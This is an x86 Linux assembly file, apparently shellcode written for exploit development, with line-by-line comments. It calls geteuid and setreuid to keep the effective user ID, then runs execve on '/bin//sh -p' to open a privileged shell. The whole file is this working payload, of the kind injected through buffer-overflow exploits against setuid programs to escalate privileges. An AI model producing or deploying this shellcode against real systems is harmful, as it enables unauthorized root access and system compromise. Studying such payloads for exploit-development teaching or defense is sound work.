section .text
global _start

_start:
	; geteuid() syscall, eax contains euid at the end
	mov al, 49	;moves 49 to the first 8 bits of eax register
	int 0x80	;system interrupt eax now contains euid
	
	;setreuid(geuid(),geteuid()) syscall
	mov ebx, eax	;moves euid to ebx register, the first positional argument
	mov ecx, eax	;moves euid to ecx register, the second positional argument
	xor eax, eax	;clears eax register so syscall works properly
	mov al, 70	;moves 70 to the first 8 bits of eax register
	int 0x80	;system interrupt, command is executed
	
	;spawn sh shell
	xor eax, eax	;clears eax register, 0 to push and no leftovers
	push eax	;push nothing to stack
	push 0x68732f2f	;push '//sh' to stack
	push 0x6e69622f	;push '/bin' to stack
	mov ebx, esp	;moves the stack pointer to ebx register, ebx now points to '/bin//sh'
	push eax	;push nothing to stack
	push word 0x702d;push '-p' to stack, only necessary bits
	mov esi, esp	;esi points to the current location of stack pointer, points to '-p'
	push eax	;push nothing to stack
	push esi	;push esi, pointer to '-p' to the stack
	push ebx	;push '/bin//sh' to stack, stack now contains '/bin//sh', '-p'
	mov ecx, esp	;store the current stack pointer in ecx, ecx now points to ['/bin//sh', '-p']
	xor edx, edx	;edx, third positional argument, contains nothing
	mov al, 0x0b	;first 8 bits of eax contain the syscall for execve
	int 0x80	;system interrupt, syscall runs
	
